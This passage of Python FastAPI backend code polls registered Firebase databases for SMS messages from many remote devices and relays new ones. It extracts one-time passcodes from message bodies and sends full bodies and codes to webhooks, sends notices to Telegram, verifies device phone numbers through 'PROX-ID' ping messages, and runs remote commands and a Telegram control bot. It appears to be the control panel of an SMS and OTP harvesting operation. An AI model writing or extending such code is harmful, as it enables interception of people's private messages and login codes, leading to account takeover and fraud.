        key_path.write_bytes(Fernet.generate_key())
        try:
            os.chmod(key_path, 0o600)
        except OSError:
            pass
    return Fernet(key_path.read_bytes().strip())

class FirebaseAccountRegistration(BaseModel):
    database_url: str = Field(min_length=8, max_length=220)
    auth_key: str = Field(min_length=1, max_length=4096)

    @field_validator("database_url")
    @classmethod
    def validate_database_url(cls, value):
        value = value.strip().rstrip("/")
        if not value.startswith(("https://", "http://")):
            value = "https://" + value
        if value.startswith("http://"):
            value = "https://" + value[7:]
        parts = value.split("/")
        host = parts[2].split(":")[0].lower() if len(parts) > 2 else ""
        if not host or not re.search(r"(?:firebaseio\.com|firebasedatabase\.app)$", host, re.I):
            raise ValueError("Enter a valid HTTPS Firebase Realtime Database URL")
        return f"https://{host}"

@app.post("/api/firebase/accounts", dependencies=[Depends(require_dashboard_auth)])
async def register_firebase_account(payload: FirebaseAccountRegistration):
    host = payload.database_url.split("/")[2].lower()
    encrypted = _fernet().encrypt(payload.auth_key.encode())
    from datetime import datetime, timezone
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO firebase_accounts(host,database_url,encrypted_auth,updated_at) VALUES(?,?,?,?) "
            "ON CONFLICT(host) DO UPDATE SET database_url=excluded.database_url, encrypted_auth=excluded.encrypted_auth, updated_at=excluded.updated_at",
            (host, payload.database_url, encrypted, datetime.now(timezone.utc).isoformat())
        )
    _save_accounts_backup_file()
    audit_event("firebase.register", host)
    return {"ok": True, "registered": True, "host": host, "worker": "server-side"}


class FirebaseAccountsSync(BaseModel):
    accounts: list[FirebaseAccountRegistration] = Field(default_factory=list)

@app.put("/api/firebase/accounts/sync", dependencies=[Depends(require_dashboard_auth)])
async def sync_firebase_accounts(payload: FirebaseAccountsSync):
    from datetime import datetime, timezone
    synced = set()
    with db_conn() as conn:
        for item in payload.accounts:
            host = item.database_url.split("/")[2].lower()
            encrypted = _fernet().encrypt(item.auth_key.encode())
            conn.execute(
                "INSERT INTO firebase_accounts(host,database_url,encrypted_auth,updated_at) VALUES(?,?,?,?) "
                "ON CONFLICT(host) DO UPDATE SET database_url=excluded.database_url, encrypted_auth=excluded.encrypted_auth, updated_at=excluded.updated_at",
                (host, item.database_url, encrypted, datetime.now(timezone.utc).isoformat())
            )
            synced.add(host)
        existing = [r[0] for r in conn.execute("SELECT host FROM firebase_accounts").fetchall()]
        removed = [host for host in existing if host not in synced]
        for host in removed:
            conn.execute("DELETE FROM firebase_accounts WHERE host=?", (host,))
    _save_accounts_backup_file()
    audit_event("firebase.sync", f"accounts={len(synced)} removed={len(removed)}")
    return {"ok": True, "synced": len(synced), "removed": len(removed)}


class WebsiteFavoritesSync(BaseModel):
    device_ids: list[str] = Field(default_factory=list)

@app.put("/api/firebase/favorites/sync", dependencies=[Depends(require_dashboard_auth)])
async def sync_website_favorites(payload: WebsiteFavoritesSync):
    from datetime import datetime, timezone
    clean = list(dict.fromkeys(str(x).strip()[:180] for x in payload.device_ids if str(x).strip()))
    with db_conn() as conn:
        conn.execute("DELETE FROM website_device_favorites")
        now = datetime.now(timezone.utc).isoformat()
        conn.executemany(
            "INSERT INTO website_device_favorites(device_id,updated_at) VALUES(?,?)",
            [(device_id, now) for device_id in clean]
        )
    audit_event("firebase.favorites.sync", f"count={len(clean)}")
    return {"ok": True, "synced": len(clean)}

@app.get("/api/firebase/accounts", dependencies=[Depends(require_dashboard_auth)])
async def list_firebase_accounts():
    with db_conn() as conn:
        rows = conn.execute("SELECT host,database_url,updated_at FROM firebase_accounts ORDER BY host").fetchall()
    return {"accounts": [{"host": r[0], "database_url": r[1], "updated_at": r[2]} for r in rows]}

@app.delete("/api/firebase/accounts/{host}", dependencies=[Depends(require_dashboard_auth)])
async def delete_firebase_account(host: str):
    with db_conn() as conn:
        cur = conn.execute("DELETE FROM firebase_accounts WHERE host=?", (host.lower(),))
    audit_event("firebase.delete", host)
    return {"ok": True, "deleted": cur.rowcount > 0}

@app.get("/api/firebase/worker-status", dependencies=[Depends(require_dashboard_auth)])
async def firebase_worker_status():
    with db_conn() as conn:
        accounts = conn.execute("SELECT COUNT(*) FROM firebase_accounts").fetchone()[0]
        seen = conn.execute("SELECT COUNT(*) FROM firebase_sms_seen").fetchone()[0]
    return {"ok": True, "running": _firebase_worker_task is not None and not _firebase_worker_task.done(),
            "registered_accounts": accounts, "seen_messages": seen, "mode": "server-side"}


# Provider selection is stored server-side and controls Telegram forwarding.

class ProviderSelection(BaseModel):
    senders: list[str] = Field(default_factory=list)
    all_providers: bool = False

class ProviderDiscovery(BaseModel):
    senders: list[str] = Field(default_factory=list)

@app.post("/api/telegram/providers/discover", dependencies=[Depends(require_dashboard_auth)])
async def discover_telegram_providers(payload: ProviderDiscovery):
    clean, seen = [], set()
    for raw in payload.senders:
        sender = str(raw).strip()[:180]
        key = sender.casefold()
        if sender and key not in seen:
            seen.add(key)
            clean.append(sender)
    with db_conn() as conn:
        for sender in clean:
            exists = conn.execute(
                "SELECT 1 FROM telegram_providers WHERE sender=? COLLATE NOCASE LIMIT 1",
                (sender,)
            ).fetchone()
            if not exists:
                conn.execute(
                    "INSERT INTO telegram_providers(sender,selected) VALUES(?,0)",
                    (sender,)
                )
        rows = conn.execute(
            "SELECT sender,selected FROM telegram_providers ORDER BY sender COLLATE NOCASE"
        ).fetchall()
    return {"ok": True, "discovered": len(clean),
            "providers": [{"sender": r[0], "selected": bool(r[1])} for r in rows]}

@app.get("/api/telegram/providers", dependencies=[Depends(require_dashboard_auth)])
async def get_telegram_providers():
    with db_conn() as conn:
        rows = conn.execute("SELECT sender,selected FROM telegram_providers ORDER BY sender COLLATE NOCASE").fetchall()
        all_row = conn.execute("SELECT all_selected FROM telegram_provider_state WHERE id=1").fetchone()
    return {"providers":[{"sender":r[0],"selected":bool(r[1])} for r in rows],
            "all_providers":bool(all_row[0]) if all_row else False}

@app.put("/api/telegram/providers", dependencies=[Depends(require_dashboard_auth)])
async def save_telegram_providers(payload: ProviderSelection):
    clean, seen = [], set()
    for raw in payload.senders:
        sender = str(raw).strip()[:180]
        key = sender.casefold()
        if sender and key not in seen:
            seen.add(key)
            clean.append(sender)
    with db_conn() as conn:
        canonical = []
        for sender in clean:
            existing = conn.execute(
                "SELECT sender FROM telegram_providers WHERE sender=? COLLATE NOCASE LIMIT 1",
                (sender,)
            ).fetchone()
            value = existing[0] if existing else sender
            if not existing:
                conn.execute(
                    "INSERT INTO telegram_providers(sender,selected) VALUES(?,0)",
                    (value,)
                )
            canonical.append(value)
        conn.execute("UPDATE telegram_providers SET selected=0")
        for sender in canonical:
            conn.execute("UPDATE telegram_providers SET selected=1 WHERE sender=? COLLATE NOCASE", (sender,))
        conn.execute(
            "UPDATE telegram_provider_state SET all_selected=? WHERE id=1",
            (1 if payload.all_providers else 0,)
        )
    audit_event("telegram.providers.update", f"count={len(canonical)} all={payload.all_providers}")
    return {"ok": True, "selected": canonical, "all_providers": payload.all_providers}

# Personal Telegram SMS forwarding. Credentials are read at request time from
# environment/.env; no bot token is returned to the browser or status endpoint.
_telegram_settings_cache = None

def telegram_settings():
    global _telegram_settings_cache
    if _telegram_settings_cache is None:
        token = os.getenv("TELEGRAM_BOT_TOKEN", "").strip()
        raw_chats = (os.getenv("TELEGRAM_CHAT_IDS", "").strip()
                     or os.getenv("TELEGRAM_CONTROL_CHAT_IDS", "").strip())
        chats = [x.strip() for x in raw_chats.split(",") if x.strip()]
        filters_raw = os.getenv("TELEGRAM_SENDER_FILTERS", "").strip()
        filters = [x.strip().lower() for x in filters_raw.split(",") if x.strip()]
        _telegram_settings_cache = (token, chats, filters)
    return _telegram_settings_cache

class TelegramSmsEvent(BaseModel):
    device_id: str = Field(min_length=1, max_length=180)
    device_name: str = Field(default="Device", max_length=120)
    database_host: str = Field(min_length=1, max_length=180)
    sender: str = Field(default="Unknown", max_length=180)
    body: str = Field(min_length=1, max_length=5000)
    timestamp: str = Field(default="", max_length=100)
    firebase_key: str = Field(default="", max_length=180)

class TelegramTestRequest(BaseModel):
    message: str = Field(default="PRO X Telegram connection test", max_length=300)

_tg_seen = deque(maxlen=5000)
_tg_seen_set = set()

def _telegram_duplicate_key(payload):
    raw = "|".join([payload.database_host.lower(), payload.device_id, payload.sender, payload.body, payload.timestamp, payload.firebase_key])
    return hashlib.sha256(raw.encode("utf-8", errors="replace")).hexdigest()

async def _telegram_send(text, max_retries=4, dedupe_fingerprint=None):
    token, chats, _ = telegram_settings()
    if not token or not chats:
        raise HTTPException(503, "Telegram is not configured. Set TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_IDS in backend/.env.")
    sent = 0
    async with httpx.AsyncClient(timeout=15) as client:
        for chat_id in chats:
            if dedupe_fingerprint:
                with db_conn() as conn:
                    delivered = conn.execute(
                        "SELECT 1 FROM firebase_sms_deliveries WHERE fingerprint=? AND chat_id=?",
                        (dedupe_fingerprint, str(chat_id))
                    ).fetchone()
                if delivered:
                    continue
            for attempt in range(max_retries):
                try:
                    response = await client.post(
                        f"https://api.telegram.org/bot{token}/sendMessage",
                        json={"chat_id": chat_id, "text": text[:3900], "disable_web_page_preview": True},
                    )
                except httpx.HTTPError as exc:
                    if attempt + 1 >= max_retries:
                        raise HTTPException(502, f"Telegram connection failed: {type(exc).__name__}")
                    await asyncio.sleep(min(2 ** attempt + random.random(), 12))
                    continue
                try:
                    data = response.json()
                except ValueError:
                    data = {}
                if response.status_code == 429:
                    retry_after = data.get("parameters", {}).get("retry_after", 2)
                    await asyncio.sleep(min(max(float(retry_after), 1), 60) + 0.5)
                    continue
                if response.status_code >= 500:
                    if attempt + 1 >= max_retries:
                        raise HTTPException(502, f"Telegram server error (HTTP {response.status_code})")
                    await asyncio.sleep(min(2 ** attempt + random.random(), 12))
                    continue
                if response.status_code != 200 or not data.get("ok"):
                    raise HTTPException(502, f"Telegram rejected the message (HTTP {response.status_code})")
                sent += 1
                if dedupe_fingerprint:
                    from datetime import datetime, timezone
                    with db_conn() as conn:
                        conn.execute(
                            "INSERT OR IGNORE INTO firebase_sms_deliveries(fingerprint,chat_id,delivered_at) VALUES(?,?,?)",
                            (dedupe_fingerprint, str(chat_id), datetime.now(timezone.utc).isoformat())
                        )
                break
            else:
                raise HTTPException(502, "Telegram retry limit reached")
    if dedupe_fingerprint:
        from datetime import datetime, timezone
        with db_conn() as conn:
            conn.execute(
                "INSERT OR IGNORE INTO firebase_sms_seen(fingerprint,first_seen_at) VALUES(?,?)",
                (dedupe_fingerprint, datetime.now(timezone.utc).isoformat())
            )
    return sent

@app.get("/api/telegram/status", dependencies=[Depends(require_dashboard_auth)])
async def telegram_status():
    token, chats, filters = telegram_settings()
    return {"configured": bool(token and chats), "chat_count": len(chats), "sender_filters": filters,
            "message": "Configured" if token and chats else "Add bot token and chat IDs to backend/.env"}

@app.post("/api/telegram/test", dependencies=[Depends(require_dashboard_auth)])
async def telegram_test(payload: TelegramTestRequest):
    sent = await _telegram_send(payload.message.strip() or "PRO X Telegram connection test")
    return {"ok": True, "sent_to": sent}

def _telegram_provider_allowed(sender: str) -> bool:
    # TELEGRAM_SENDER_FILTERS is an explicit environment allow-list when configured.
    _, _, env_filters = telegram_settings()
    normalized = str(sender or "").strip().casefold()
    if env_filters:
        return normalized in {value.casefold() for value in env_filters}
    with db_conn() as conn:
        state = conn.execute("SELECT all_selected FROM telegram_provider_state WHERE id=1").fetchone()
        if state and bool(state[0]):
            return True
        row = conn.execute(
            "SELECT selected FROM telegram_providers WHERE sender=? COLLATE NOCASE LIMIT 1",
            (str(sender or "")[:180],)
        ).fetchone()
    return bool(row and row[0])


def _get_blocked_providers() -> set:
    try:
        with db_conn() as conn:
            rows = conn.execute("SELECT sender_key FROM blocked_providers").fetchall()
        return {str(r[0]).strip().casefold() for r in rows if r and str(r[0]).strip()}
    except Exception:
        return set()

def _is_provider_blocked(sender: str, blocked_set: set | None = None) -> bool:
    bset = blocked_set if blocked_set is not None else _get_blocked_providers()
    if not bset:
        return False
    s = str(sender or "").strip().casefold()
    if not s:
        return False
    return any(b == s or b in s for b in bset)

async def _dispatch_webhooks(sender: str, body: str, otp: str, device_id: str, device_name: str, host: str):
    try:
        with db_conn() as conn:
            hooks = conn.execute("SELECT url, otp_only FROM webhooks WHERE enabled=1").fetchall()
        if not hooks:
            return
        client = _get_http_client()
        payload = {"sender": sender, "body": body, "otp": otp, "is_otp": bool(otp), "device_id": device_id, "device_name": device_name, "host": host, "at": _now_iso()}
        for url, otp_only in hooks:
            if otp_only and not otp:
                continue
            try:
                await client.post(url, json=payload, timeout=4.0)
            except Exception:
                pass
    except Exception:
        pass

async def _server_forward_sms(device_id, payload):
    """Forward newly observed SMS from registered Firebase devices to the configured personal bot."""
    sender = str(payload.get("sender") or payload.get("from") or payload.get("address") or "Unknown")[:180]
    body = str(payload.get("body") or payload.get("message") or payload.get("text") or payload.get("sms") or "")[:5000]
    stamp = str(payload.get("timestamp") or payload.get("timeStamp") or payload.get("createdAt") or payload.get("date") or payload.get("time") or "")[:100]
    if not body.strip():
        return {"ok": False, "skipped": "empty_body"}
    raw_device_ref = str(device_id)
    inferred_host, sep, inferred_dev_id = raw_device_ref.partition(":")
    database_host = str(payload.get("database_host") or payload.get("host") or (inferred_host if sep else "registered-firebase"))[:180]
    clean_device_id = (inferred_dev_id if sep else raw_device_ref)[:180]
    watch_key = raw_device_ref[:360] if sep else f"{database_host}:{clean_device_id}"[:360]
    device_watched = False
    try:
        with db_conn() as conn:
            row = conn.execute(
                "SELECT enabled FROM telegram_device_watches WHERE device_key=?",
                (watch_key,)
            ).fetchone()
            device_watched = bool(row and row[0])
    except Exception:
        device_watched = False
    alerts_paused = False
    try:
        with db_conn() as conn:
            prow = conn.execute("SELECT value FROM system_settings WHERE key='alerts_paused'").fetchone()
            alerts_paused = bool(prow and str(prow[0]).strip().lower() in ("1", "true", "yes", "on"))
    except Exception:
        alerts_paused = False
    if alerts_paused:
        return {"ok": True, "skipped": "alerts_paused"}
    if _is_provider_blocked(sender):
        log.info("telegram.forward_skipped provider_blocked sender=%s", sender)
        return {"ok": True, "skipped": "provider_blocked"}
    try:
        _otp_code, _ = extract_otp(body)
        _publish_delta(new_messages=[{
            "uid": f"{database_host}:{clean_device_id}:{payload.get('firebase_key', '')}:{stamp}:{sender}",
            "device_id": clean_device_id,
            "device_name": str(payload.get("device_name") or clean_device_id),
            "host": database_host,
            "sender": sender,
            "body": body,
            "otp": _otp_code or "",
            "is_otp": bool(_otp_code),
            "timestamp": stamp or int(time.time() * 1000),
            "online": True,
        }])
        asyncio.create_task(_dispatch_webhooks(sender=sender, body=body, otp=_otp_code or "", device_id=clean_device_id, device_name=str(payload.get("device_name") or clean_device_id), host=database_host))
    except Exception:
        pass
    if not _telegram_provider_allowed(sender) and not device_watched:
        log.info("telegram.forward_skipped provider_not_selected device_not_watched=true sender=%s", sender)
        return {"ok": True, "skipped": "provider_not_selected"}
    alias_name = ""
    try:
        with db_conn() as conn:
            arow = conn.execute("SELECT alias FROM device_aliases WHERE device_key=?", (watch_key,)).fetchone()
            if arow and arow[0]:
                alias_name = str(arow[0]).strip()
    except Exception:
        alias_name = ""
    resolved_name = alias_name or str(payload.get("device_name") or payload.get("deviceName") or clean_device_id)
    event = TelegramSmsEvent(
        device_id=clean_device_id,
        device_name=resolved_name[:120],
        database_host=database_host,
        sender=sender,
        body=body,
        timestamp=stamp,
        firebase_key=str(payload.get("__key") or payload.get("firebase_key") or "")[:180],
    )
    fingerprint = _telegram_duplicate_key(event)
    with db_conn() as conn:
        persisted = conn.execute(
            "SELECT 1 FROM firebase_sms_seen WHERE fingerprint=?", (fingerprint,)
        ).fetchone()
    if persisted or fingerprint in _tg_seen_set:
        return {"ok": True, "duplicate": True}
    # Claim before sending to suppress concurrent duplicate events; release on failure for retry.
    if len(_tg_seen) == _tg_seen.maxlen:
        expired = _tg_seen[0]
        _tg_seen_set.discard(expired)
    _tg_seen.append(fingerprint)
    _tg_seen_set.add(fingerprint)
    # Privacy-preserving notification: do not transmit SMS body or authentication codes.
    message = (
        "PRO X | New SMS event\n"
        f"Device: {event.device_name} ({event.device_id})\n"
        f"Sender: {event.sender}\n"
        f"Time: {event.timestamp or 'Not provided'}\n"
        "Message content: hidden in Telegram notification"
    )
    try:
        sent = await _telegram_send(message, dedupe_fingerprint=fingerprint)
    except Exception:
        _tg_seen_set.discard(fingerprint)
        with suppress(ValueError):
            _tg_seen.remove(fingerprint)
        raise
    try:
        from datetime import datetime, timezone
        with db_conn() as conn:
            conn.execute(
                "INSERT INTO sms_event_feed(at,device_key,device_id,device_name,database_host,sender,timestamp,forwarded) VALUES(?,?,?,?,?,?,?,?)",
                (datetime.now(timezone.utc).isoformat(), watch_key, event.device_id, event.device_name, event.database_host, event.sender, event.timestamp or "", int(bool(sent))),
            )
    except Exception:
        pass
    log.info("telegram.sms_forwarded device=%s sender=%s chats=%d", event.device_id, sender, sent)
    return {"ok": True, "sent_to": sent, "content_hidden": True}


@app.post("/api/telegram/sms", dependencies=[Depends(require_dashboard_auth)])
async def telegram_sms(payload: TelegramSmsEvent):
    result = await _server_forward_sms(payload.device_id, payload.model_dump() if hasattr(payload, "model_dump") else payload.dict())
    return result

async def _firebase_poll_once():
    from datetime import datetime, timezone
    started = time.monotonic()
    with db_conn() as conn:
        accounts = conn.execute("SELECT host,database_url,encrypted_auth FROM firebase_accounts").fetchall()
    for host, database_url, encrypted_auth in accounts:
        try:
            auth = _fernet().decrypt(bytes(encrypted_auth)).decode()
            async with httpx.AsyncClient(timeout=15) as client:
                # shallow=true discovers device IDs without downloading all SMS bodies.
                index_response = await client.get(
                    f"{database_url}/messages.json",
                    params={"auth": auth, "shallow": "true"},
                    headers={"Accept": "application/json"},
                )
                if index_response.status_code != 200:
                    log.warning("firebase.index_failed host=%s status=%s", host, index_response.status_code)
                    continue
                index = index_response.json()
                if not isinstance(index, dict):
                    continue
                for device_id in index:
                    device_id = str(device_id)
                    device_key = f"{host}:{device_id}"
                    with db_conn() as conn:
                        baseline = conn.execute(
                            "SELECT last_key FROM firebase_device_baselines WHERE device_key=?", (device_key,)
                        ).fetchone()
                    last_key = baseline[0] if baseline else None
                    params = {"auth": auth, "orderBy": '"$key"'}
                    if last_key:
                        params["startAt"] = json.dumps(str(last_key))
                    else:
                        params["limitToLast"] = "200"
                    response = await client.get(
                        f"{database_url}/messages/{quote(device_id, safe='')}.json",
                        params=params, headers={"Accept": "application/json"}
                    )
                    if response.status_code != 200:
                        log.warning("firebase.device_failed host=%s device=%s status=%s", host, device_id, response.status_code)
                        continue
                    messages = response.json()
                    if isinstance(messages, dict):
                        items = [{**v, "__key": str(k)} if isinstance(v, dict) else {"body": str(v), "__key": str(k)} for k, v in messages.items()]
                    elif isinstance(messages, list):
                        items = [{**v, "__key": str(i)} if isinstance(v, dict) else {"body": str(v), "__key": str(i)} for i, v in enumerate(messages)]
                    else:
                        items = []
                    def _key_order(k):
                        s = str(k or "")
                        return (0, int(s), s) if s.isdigit() else (1, 0, s)

                    items.sort(key=lambda x: _key_order(x.get("__key", "")))
                    latest_key = str(items[-1].get("__key", "")) if items else (last_key or "")
                    # Collect provider discoveries in memory; write them in one batch per device.
                    provider_senders = {
                        str(item.get("sender") or item.get("from") or item.get("address") or "Unknown").strip()[:180]
                        for item in items
                    }
                    provider_senders.discard("")
                    if not baseline:
                        # Establish a bounded baseline without forwarding historical messages.
                        processed_key = latest_key or ""
                    else:
                        processed_key = str(last_key or "")
                        last_order = _key_order(last_key) if last_key else None
                        for item in items:
                            key = str(item.get("__key", ""))
                            try:
                                _msg_body = str(item.get("body") or item.get("message") or item.get("text") or item.get("sms") or "")
                                _msg_sender = str(item.get("sender") or item.get("from") or item.get("address") or "")
                                _ping_match = re.search(r"PROX-ID:([^|\s]+)(?:\|SIM:([012]))?(?:\|HOST:([^|\s]+))?", _msg_body, re.I)
                                _compact_match = None if _ping_match else re.fullmatch(r"\s*([A-Za-z0-9_.\-]{3,64})\s+([01])\s*", _msg_body)
                                if _ping_match or _compact_match:
                                    if _ping_match:
                                        _src_id = _ping_match.group(1).strip()
                                        _raw_sim = int(_ping_match.group(2)) if _ping_match.group(2) is not None else 0
                                        _src_sim = 0 if _raw_sim == 0 else (1 if _raw_sim in (1, 2) else 0)
                                        _src_host = (_ping_match.group(3) or host).strip().lower()
                                    else:
                                        _src_id = _compact_match.group(1).strip()
                                        _src_sim = int(_compact_match.group(2))
                                        _src_host = host.strip().lower()
                                    _s_digits = re.sub(r"\D", "", _msg_sender)
                                    _s_phone = _s_digits[-10:] if len(_s_digits) >= 10 else ""
                                    if re.fullmatch(r"[6-9]\d{9}", _s_phone):
                                        _src_key = f"{_src_host}:{_src_id}"
                                        _persist_verified_number(_src_key, _src_id, _src_host, _s_phone, _src_sim, f"PING_TO:{device_id}")
                            except Exception:
                                pass
                            if last_order is not None and _key_order(key) <= last_order:
                                continue
                            try:
                                item_payload = {**item, "database_host": item.get("database_host") or host}
                                await _server_forward_sms(device_key, item_payload)
                                processed_key = key
                            except Exception as exc:
                                log.warning("telegram.forward_failed device=%s error=%s", device_id, type(exc).__name__)
                                # Stop only this device's ordered message stream. Other devices continue.
                                break
                    # One short write transaction per device, not one schema-checking connection per SMS.
                    with db_conn() as conn:
                        if provider_senders:
                            conn.executemany(
                                "INSERT OR IGNORE INTO telegram_providers(sender,selected) VALUES(?,0)",
                                [(sender,) for sender in provider_senders]
                            )
                        if not baseline:
                            conn.execute(
                                "INSERT OR IGNORE INTO firebase_device_baselines(device_key,established_at,last_key) VALUES(?,?,?)",
                                (device_key, datetime.now(timezone.utc).isoformat(), processed_key)
                            )
                        elif processed_key:
                            conn.execute(
                                "UPDATE firebase_device_baselines SET last_key=? WHERE device_key=?",
                                (processed_key, device_key)
                            )
        except Exception as exc:
            log.exception("firebase.poll_error host=%s error=%s", host, type(exc).__name__)
    log.info("firebase.poll_complete accounts=%d duration_ms=%d", len(accounts), int((time.monotonic()-started)*1000))

async def _purge_old_fingerprints(days=30):
    from datetime import datetime, timezone, timedelta
    cutoff = (datetime.now(timezone.utc) - timedelta(days=days)).isoformat()
    with db_conn() as conn:
        old_fingerprints = [r[0] for r in conn.execute(
            "SELECT fingerprint FROM firebase_sms_seen WHERE first_seen_at < ?", (cutoff,)
        ).fetchall()]
        if old_fingerprints:
            conn.executemany(
                "DELETE FROM firebase_sms_deliveries WHERE fingerprint=?",
                [(fingerprint,) for fingerprint in old_fingerprints]
            )
        deleted = conn.execute("DELETE FROM firebase_sms_seen WHERE first_seen_at < ?", (cutoff,)).rowcount
    if deleted:
        log.info("firebase.seen_purged deleted=%d", deleted)

async def _render_keepalive_ping():
    ext_url = (os.getenv("RENDER_EXTERNAL_URL", "") or os.getenv("PUBLIC_BASE_URL", "")).strip().rstrip("/")
    if not ext_url:
        return
    try:
        async with httpx.AsyncClient(timeout=8) as client:
            await client.get(f"{ext_url}/api/health")
    except Exception:
        pass

async def _firebase_worker_loop():
    last_purge = 0.0
    interval = max(10, int(os.getenv("FIREBASE_POLL_SECONDS", "20")))
    log.info("firebase.worker_loop_started interval=%s", interval)
    while True:
        try:
            await _firebase_poll_once()
            try:
                await v3_run_due_commands()
            except Exception:
                pass
            await _auto_pilot_ping_unverified()
            await _render_keepalive_ping()
            if time.monotonic() - last_purge >= 86400:
                await _purge_old_fingerprints(30)
                try:
                    _ret_days = max(1, int(os.getenv("SMS_RETENTION_DAYS", "30")))
                    _cutoff = (datetime.now(timezone.utc) - timedelta(days=_ret_days)).isoformat()
                    with db_conn() as _conn:
                        _conn.execute("DELETE FROM sms_body_store WHERE stored_at < ?", (_cutoff,))
                        _conn.execute("DELETE FROM sms_event_feed WHERE at < ?", (_cutoff,))
                        _conn.execute("DELETE FROM audit_log WHERE at < ?", (_cutoff,))
                except Exception:
                    pass
                last_purge = time.monotonic()
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            log.exception("firebase.worker_iteration_failed error=%s", type(exc).__name__)
        await asyncio.sleep(interval)

_firebase_worker_task = None
_worker_lock = None
_worker_is_leader = False
_telegram_control_bot = None

@app.on_event("startup")
async def _start_firebase_worker():
    global _firebase_worker_task, _worker_lock, _worker_is_leader
    if not os.getenv("DASHBOARD_TOKEN", "").strip():
        log.error("security.dashboard_token_missing protected_routes_unavailable=true")
    if not os.getenv("PROX_CREDENTIAL_ENCRYPTION_KEY", "").strip():
        log.warning("security.encryption_key_generated_or_loaded_from_local_file=true")
    lock_path = os.getenv("WORKER_LOCK_PATH", "").strip() or str(Path(DB_PATH).with_suffix(".worker.lock"))
    Path(lock_path).resolve().parent.mkdir(parents=True, exist_ok=True)
    _worker_lock = FileLock(lock_path)
    try:
        _worker_lock.acquire(timeout=0)
        _worker_is_leader = True
        _firebase_worker_task = asyncio.create_task(_firebase_worker_loop())
        log.info("firebase.worker_started leader=true")
    except FileLockTimeout:
        _worker_is_leader = False
        log.info("firebase.worker_skipped leader=false")
    # Start one long-polling Telegram command bot; file lock prevents duplicate pollers.
    global _telegram_control_bot
    try:
        try:
            from .telegram_control import TelegramControlBot
        except ImportError:
            from telegram_control import TelegramControlBot
        import sys
        _telegram_control_bot = TelegramControlBot(sys.modules[__name__])
        await _telegram_control_bot.start()
    except Exception as exc:
        log.exception("telegram.control_start_failed error=%s", type(exc).__name__)


@app.on_event("shutdown")
async def _stop_firebase_worker():
    global _firebase_worker_task, _worker_lock, _worker_is_leader
    if _firebase_worker_task and not _firebase_worker_task.done():
        _firebase_worker_task.cancel()
        with suppress(asyncio.CancelledError):
            await _firebase_worker_task
    if _worker_lock and _worker_lock.is_locked:
        _worker_lock.release()
    _worker_is_leader = False
    if _telegram_control_bot:
        await _telegram_control_bot.stop()


# ═══════════════════════════════════════════════════════════════════════════
# PURE-HTML FRONTEND (no JavaScript anywhere)
#
# Every page is rendered server-side by Python (Jinja2 templates in
# backend/templates/) and every action is a plain HTML form that reloads
# the page (POST-redirect-GET). No script tags, no inline event handlers, no
# fetch, no .js files. The JSON /api/* routes below are unchanged, so
# scripts, the Telegram bot and any API client keep working.
# ═══════════════════════════════════════════════════════════════════════════

from jinja2 import Environment as _JinjaEnvironment, FileSystemLoader as _JinjaLoader, select_autoescape as _jinja_autoescape
from types import SimpleNamespace as _SimpleNamespace

_TEMPLATES_DIR = Path(__file__).resolve().parent / "templates"
_jinja_env = _JinjaEnvironment(
    loader=_JinjaLoader(str(_TEMPLATES_DIR)),
    autoescape=_jinja_autoescape(["html", "xml"]),
)


def _render_page(name: str, status: int = 200, **ctx):
    tpl = _jinja_env.get_template(name)
    return HTMLResponse(tpl.render(**ctx), status_code=status)


def _html_token_from_request(request: Request) -> str:
    """Dashboard token from cookie, header, or ?key= (GET only)."""
    tok = (request.cookies.get("prox_token") or "").strip()
    if tok:
        return tok
    auth = request.headers.get("authorization", "")
    if auth.lower().startswith("bearer "):
        return auth[7:].strip()
    xk = request.headers.get("x-api-key", "")
    if xk:
        return xk.strip()
    if request.method.upper() in ("GET", "HEAD", "OPTIONS"):
        q = request.query_params.get("key", "")
        if q:
            return str(q).strip()
    return ""


def _html_auth(request: Request):
    """Return (authed, is_viewer) for the HTML pages."""
    expected = os.getenv("DASHBOARD_TOKEN", "").strip()
    viewer = os.getenv("VIEWER_TOKEN", "").strip()
    if not expected:
        return False, False
    tok = _html_token_from_request(request)
    if tok and secrets.compare_digest(tok, expected):
        return True, False
    if viewer and tok and secrets.compare_digest(tok, viewer):
        return True, True
    return False, False


def _html_require(request: Request, write: bool = False):
    """None when the request may proceed, else a response to return."""
    authed, is_viewer = _html_auth(request)
    if not authed:
        return RedirectResponse(url="/login", status_code=302)
    if write and is_viewer:
        return _render_page("login.html", status=403, authed=True, viewer=True,
                            page="", msg="", err="Viewer token is read-only — admin token required for changes.",
                            token_missing=False)
    return None


def _html_base_ctx(request: Request, page: str = ""):
    authed, is_viewer = _html_auth(request)
    return {
        "authed": authed,
        "viewer": is_viewer,
        "page": page,
        "msg": (request.query_params.get("msg") or "").strip()[:300],
        "err": (request.query_params.get("err") or "").strip()[:300],
    }


def _html_stats():
    with db_conn() as conn:
        total_checks = conn.execute("SELECT COUNT(*) FROM check_cache").fetchone()[0]
        active_checks = conn.execute("SELECT COUNT(*) FROM check_cache WHERE verdict='ACTIVE'").fetchone()[0]
        empty_checks = conn.execute("SELECT COUNT(*) FROM check_cache WHERE verdict='EMPTY'").fetchone()[0]
        accounts = conn.execute("SELECT COUNT(*) FROM firebase_accounts").fetchone()[0]
        seen_sms = conn.execute("SELECT COUNT(*) FROM firebase_sms_seen").fetchone()[0]
        deliveries = conn.execute("SELECT COUNT(*) FROM firebase_sms_deliveries").fetchone()[0]
        recent = conn.execute(
            "SELECT service, number, verdict, operator, checked_at FROM check_cache ORDER BY checked_at DESC LIMIT 10"
        ).fetchall()
    return {
        "total_checks": total_checks,
        "active_checks": active_checks,
        "empty_checks": empty_checks,
        "accounts": accounts,
        "seen_sms": seen_sms,
        "deliveries": deliveries,
        "recent_checks": [
            {"service": r[0], "number": r[1], "verdict": r[2], "operator": r[3], "checked_at": r[4]}
            for r in recent
        ],
    }


def _html_accounts():
    with db_conn() as conn:
        rows = conn.execute("SELECT host, database_url, updated_at FROM firebase_accounts ORDER BY host").fetchall()
    return [{"host": r[0], "database_url": r[1], "updated_at": r[2]} for r in rows]


def _html_platforms():
    try:
        data = _nex_list_platforms()
        return data.get("platforms", []), data.get("active_count", 0), data.get("total_count", len(data.get("platforms", [])))
    except Exception:
        return [], 0, 0


def _html_telegram():
    token, chats, filters = telegram_settings()
    return {"configured": bool(token and chats), "chat_count": len(chats),
            "message": "Configured" if token and chats else "Add bot token and chat IDs to backend/.env"}


def _html_worker():
    with db_conn() as conn:
